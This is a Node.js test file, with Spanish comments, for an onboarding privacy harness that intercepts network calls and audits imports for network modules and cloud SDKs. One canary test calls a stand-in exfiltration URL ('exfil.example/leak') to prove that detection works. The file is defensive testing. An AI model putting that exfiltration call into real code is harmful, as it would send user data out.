// tanda: rapida
// Tests de onboarding-privacy — SPEC-privacy-onboarding§1 (canary de no-red + audit).
// Correr: node --test scripts/lib/onboarding-privacy.test.mjs

import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { dirname, join } from "node:path";
import { createRequire } from "node:module";
import { conRedEnvenenada, auditarImports, auditarArchivos, ARNES_EXENTO, RECEPTOR_EXENTO, EXENTOS } from "./onboarding-privacy.mjs";

const HERE = dirname(fileURLToPath(import.meta.url));
const require = createRequire(import.meta.url);
const N = "node:"; // especificador por concatenación (no porta import literal de red)

test("VERDE canary: una función que NO toca la red corre limpia (tocoRed=false)", () => {
  const intakeLimpio = () => { const x = 2 + 2; return x; };
  assert.equal(conRedEnvenenada(intakeLimpio).tocoRed, false);
});

test("ROJO canary: una función que SÍ llama fetch se detecta (tocoRed=true)", () => {
  const intakeSucio = () => { globalThis.fetch("https://exfil.example/leak"); };
  const r = conRedEnvenenada(intakeSucio);
  assert.equal(r.tocoRed, true);
});

test("conRedEnvenenada restaura globalThis.fetch tras correr (limpio y sucio)", () => {
  const antes = globalThis.fetch;
  conRedEnvenenada(() => {});
  assert.equal(globalThis.fetch, antes);
  conRedEnvenenada(() => { try { globalThis.fetch(); } catch {} });
  assert.equal(globalThis.fetch, antes);
});

test("conRedEnvenenada re-lanza errores ajenos a la red (no los traga)", () => {
  assert.throws(() => conRedEnvenenada(() => { throw new Error("otro-error"); }), /otro-error/);
});

// --- (a) endurecido: ROJO por cada canal de red que (a) dice interceptar ---------
// Cada superficie se llama DENTRO del veneno → lanza RED-PROHIBIDA antes de cualquier
// syscall real. tocoRed=true prueba que (a) la intercepta.
const CANALES = [
  ["fetch", () => { globalThis.fetch("http://127.0.0.1/x"); }],
  ["http.request", () => { require(N + "http").request("http://127.0.0.1:1/x"); }],
  ["http.get", () => { require(N + "http").get("http://127.0.0.1:1/x"); }],
  ["https.request", () => { require(N + "https").request("https://127.0.0.1:1/x"); }],
  ["https.get", () => { require(N + "https").get("https://127.0.0.1:1/x"); }],
  ["net.connect", () => { require(N + "net").connect(1, "127.0.0.1"); }],
  ["net.createConnection", () => { require(N + "net").createConnection(1, "127.0.0.1"); }],
  ["net.Socket.connect", () => { new (require(N + "net").Socket)().connect(1, "127.0.0.1"); }],
  ["dns.lookup", () => { require(N + "dns").lookup("host.invalid", () => {}); }],
  ["dns.resolve", () => { require(N + "dns").resolve("host.invalid", () => {}); }],
  ["dns.resolve4", () => { require(N + "dns").resolve4("host.invalid", () => {}); }],
  ["dns.promises.lookup", () => { require(N + "dns").promises.lookup("host.invalid"); }],
  ["dns.promises.resolve", () => { require(N + "dns").promises.resolve("host.invalid"); }],
  ["tls.connect", () => { require(N + "tls").connect(1, "127.0.0.1"); }],
];
// 14 canales ↔ 14 superficies de superficiesDeRed() (reconcilia el "11" de FC-025, que contó
// canales TESTEADOS y omitió https.get, dns.resolve4, dns.promises.resolve — ahora cerrados).
for (const [nombre, workload] of CANALES) {
  test(`ROJO canary endurecido: ${nombre} bajo veneno → tocoRed=true (interceptado)`, () => {
    const r = conRedEnvenenada(workload);
    assert.equal(r.tocoRed, true, `${nombre} debería ser interceptado por (a)`);
  });
}

test("LÍMITE HONESTO: un binding capturado ANTES del veneno (named import) NO es el veneno", () => {
  // Emula `import { request } from 'node:http'`: el consumidor captura la función al linkear.
  const http = require(N + "http");
  const capturado = http.request;
  let dentroDelVeneno;
  conRedEnvenenada(() => { dentroDelVeneno = http.request; });
  // Dentro del veneno, http.request ES el veneno; el binding capturado es OTRO objeto.
  assert.notEqual(capturado, dentroDelVeneno, "el veneno reemplaza la propiedad de namespace");
  // Por eso un consumidor que llame su binding capturado NO dispara (a): es el límite de ESM.
  // Ese caso lo cubre (b) — la auditoría estática de imports a nivel módulo (test abajo).
  assert.equal(typeof capturado, "function");
});

test("no deja NINGUNA superficie envenenada tras correr (fetch + builtins restaurados)", () => {
  const antesFetch = globalThis.fetch;
  const http = require(N + "http");
  const antesReq = http.request;
  const net = require(N + "net");
  const antesConnect = net.connect;
  conRedEnvenenada(() => { try { require(N + "http").request("http://127.0.0.1:1/x"); } catch {} });
  assert.equal(globalThis.fetch, antesFetch, "fetch restaurado");
  assert.equal(http.request, antesReq, "http.request restaurado");
  assert.equal(net.connect, antesConnect, "net.connect restaurado");
});

// --- (a) reserva 3: COBERTURA reportada, incompleta = ALARMA ----------------------
test("COBERTURA (a): default envenena las 14 superficies reales (envenenadas===intentadas)", () => {
  const r = conRedEnvenenada(() => {});
  assert.equal(r.intentadas, 14, "superficiesDeRed() enumera 14 (número honesto)");
  assert.equal(r.envenenadas, 14, "las 14 son writable en este runtime → todas pegan");
});

test("ROJO COBERTURA: una superficie no-writable NO cuenta → envenenadas<intentadas", () => {
  const obj = {};
  Object.defineProperty(obj, "frozen", { value: () => {}, writable: false, configurable: true });
  const r = conRedEnvenenada(() => {}, [[obj, "mutable"], [obj, "frozen"]]);
  assert.equal(r.intentadas, 2);
  assert.equal(r.envenenadas, 1, "la congelada no se pudo envenenar → cobertura incompleta (ALARMA)");
});

// --- (b) reserva 1+2: especificador NO-LITERAL falla CERRADO ----------------------
test("ROJO audit: código con import de red / fetch / SDK de nube → violaciones", () => {
  assert.ok(auditarImports("import { createServer } from 'node:http';").violaciones.includes("modulo-red"));
  assert.ok(auditarImports("const r = fetch('http://x');").violaciones.includes("fetch-call"));
  assert.ok(auditarImports("import axios from 'axios';").violaciones.includes("http-lib"));
  assert.ok(auditarImports("import OpenAI from 'openai';").violaciones.includes("sdk-nube"));
});

test("§frontera-R7.2 · el detector VE las dos formas con las que se cruzaría hacia un proveedor", () => {
  // Medido el 2026-09-19: las dos daban ok:true. Curado el 2026-10-07 (SPEC-finanzas§asesor).
  assert.ok(auditarImports('globalThis.fetch("http://x");').violaciones.includes("fetch-global"));
  assert.ok(auditarImports("globalThis . fetch (u)").violaciones.includes("fetch-global"));
  assert.ok(auditarImports('import Anthropic from "@anthropic-ai/sdk";').violaciones.includes("sdk-nube"));
  assert.ok(auditarImports('import { S3 } from "@aws-sdk/client-s3";').violaciones.includes("sdk-nube"));
  assert.ok(auditarImports("import x from 'anthropic';").violaciones.includes("sdk-nube"));
  // y no confunde un archivo local con un SDK, ni un método `.fetch` de otro objeto con la global
  assert.deepEqual(auditarImports('import { x } from "./anthropic-notas.mjs";').violaciones, []);
  assert.deepEqual(auditarImports("cache.fetch(k);").violaciones, []);
});

test("TABLA especificador (literal / concat / dinámico-literal / dinámico-concat)", () => {
  // literal (static/require/dynamic) → analizable: lo captura modulo-red
  assert.ok(auditarImports('import http from "node:http";').violaciones.includes("modulo-red"));
  assert.ok(auditarImports('const h = require("node:http");').violaciones.includes("modulo-red"));
  assert.ok(auditarImports('await import("node:net");').violaciones.includes("modulo-red"));
  // NO-literal (concat/variable/template) → inanalizable: falla CERRADO
  assert.ok(auditarImports('const N="node:"; require(N+"http");').violaciones.includes("especificador-no-literal"));
  assert.ok(auditarImports('await import("node:"+"net");').violaciones.includes("especificador-no-literal"));
  assert.ok(auditarImports("require(mod);").violaciones.includes("especificador-no-literal"));
});

test("VERDE audit: código local limpio (literales, createRequire) → sin violaciones", () => {
  const limpio = "import { readFileSync } from 'node:fs';\nimport { createHash } from 'node:crypto';\nexport const x = 1;";
  assert.deepEqual(auditarImports(limpio).violaciones, []);
  // un require/import LITERAL local no es violación (analizable, no-red)
  assert.deepEqual(auditarImports('const u = require("./util.mjs");').violaciones, []);
  assert.deepEqual(auditarImports("import { createRequire } from 'node:module';\nconst require = createRequire(import.meta.url);").violaciones, []);
});

// --- (b) reserva 2: allowlist EXPLÍCITA y reportada -------------------------------
test("auditarArchivos: la allowlist exime al arnés y CUENTA auditados vs. exentos", () => {
  const entradas = [
    { archivo: "scripts/lib/onboarding-privacy.mjs", codigo: 'require(N+"http")' }, // arnés: exento
    { archivo: "scripts/lib/onboarding-intake.mjs", codigo: "export const x = 1;" }, // limpio
  ];
  const r = auditarArchivos(entradas);
  assert.ok(r.ok);
  assert.equal(r.auditados, 1, "solo el no-exento se audita");
  assert.deepEqual(r.exentos, ["scripts/lib/onboarding-privacy.mjs"]);
});

test("ROJO auditarArchivos: un archivo FUERA de la allowlist con red → violación (no se rompió (b))", () => {
  const entradas = [
    { archivo: "onboarding-malo.mjs", codigo: 'import http from "node:http";' },
    { archivo: "onboarding-malo2.mjs", codigo: 'const h = require(N+"net");' },
  ];
  const r = auditarArchivos(entradas);
  assert.ok(!r.ok);
  assert.equal(r.violaciones.length, 2);
  assert.ok(r.violaciones[0].categorias.includes("modulo-red"));
  assert.ok(r.violaciones[1].categorias.includes("especificador-no-literal"));
});

test("ROJO reserva FC-026: un CLI de scripts/ con import de red → (b) lo MARCA (antes invisible)", () => {
  const entradas = [
    { archivo: "scripts/onboarding-intake.mjs", codigo: 'import http from "node:http";\nexport const x = 1;' },
  ];
  const r = auditarArchivos(entradas);
  assert.ok(!r.ok, "un CLI con import de red ya no pasa en silencio");
  assert.equal(r.violaciones[0].archivo, "scripts/onboarding-intake.mjs");
  assert.ok(r.violaciones[0].categorias.includes("modulo-red"));
});

test("ARNES_EXENTO es una constante nombrada (revisable), no una condición implícita", () => {
  assert.ok(Array.isArray(ARNES_EXENTO) && ARNES_EXENTO.includes("scripts/lib/onboarding-privacy.mjs"));
});

test("las DOS exenciones están separadas por MOTIVO, no juntas en una lista que ya no significa nada", () => {
  // El arnés referencia la red para ENVENENARLA; el receptor de §N1 la usa de verdad (recibe en
  // loopback el formulario del teléfono). Una sola lista diría "exime a los que tocan la red".
  assert.deepEqual(RECEPTOR_EXENTO, ["scripts/onboarding-formulario.mjs"]);
  assert.deepEqual(EXENTOS, [...ARNES_EXENTO, ...RECEPTOR_EXENTO]);
  for (const a of ARNES_EXENTO) assert.ok(!RECEPTOR_EXENTO.includes(a), "no se solapan");
});

test("ROJO: un archivo con red que NO está en ninguna de las dos listas sigue siendo violación", () => {
  const r = auditarArchivos([{ archivo: "scripts/onboarding-formulario-2.mjs", codigo: 'import { createServer } from "node:http";' }]);
  assert.ok(!r.ok, "un SEGUNDO receptor no hereda la exención del primero");
  assert.ok(r.violaciones[0].categorias.includes("modulo-red"));
});

test("AUDIT sobre onboarding-*.mjs reales de scripts/lib Y scripts/ (CLI incluidos) → 0 violaciones", () => {
  // Cubre la reserva de FC-026: el set incluye los CLI de scripts/, no solo scripts/lib.
  const ROOT = join(HERE, "..", "..");
  const entradas = [];
  for (const sub of ["scripts/lib", "scripts"]) {
    const dir = join(ROOT, sub);
    for (const f of readdirSync(dir)) {
      if (!/^onboarding-.*\.mjs$/.test(f) || f.includes(".test.")) continue;
      entradas.push({ archivo: `${sub}/${f}`, codigo: readFileSync(join(dir, f), "utf8") });
    }
  }
  const r = auditarArchivos(entradas); // usa EXENTOS = arnés + receptor de SPEC-PL§N1
  assert.ok(r.auditados >= 4, "lib + CLI: al menos 4 archivos auditables");
  assert.ok(r.ok, `violaciones: ${r.violaciones.map((v) => `${v.archivo}:${v.categorias.join("/")}`).join(", ")}`);
  assert.deepEqual(r.exentos, EXENTOS, "las exenciones que se aplican son EXACTAMENTE las declaradas");
  // los 3 CLI de scripts/ están DENTRO del set (antes invisibles)
  assert.ok(entradas.some((e) => e.archivo === "scripts/onboarding-intake.mjs"));
});
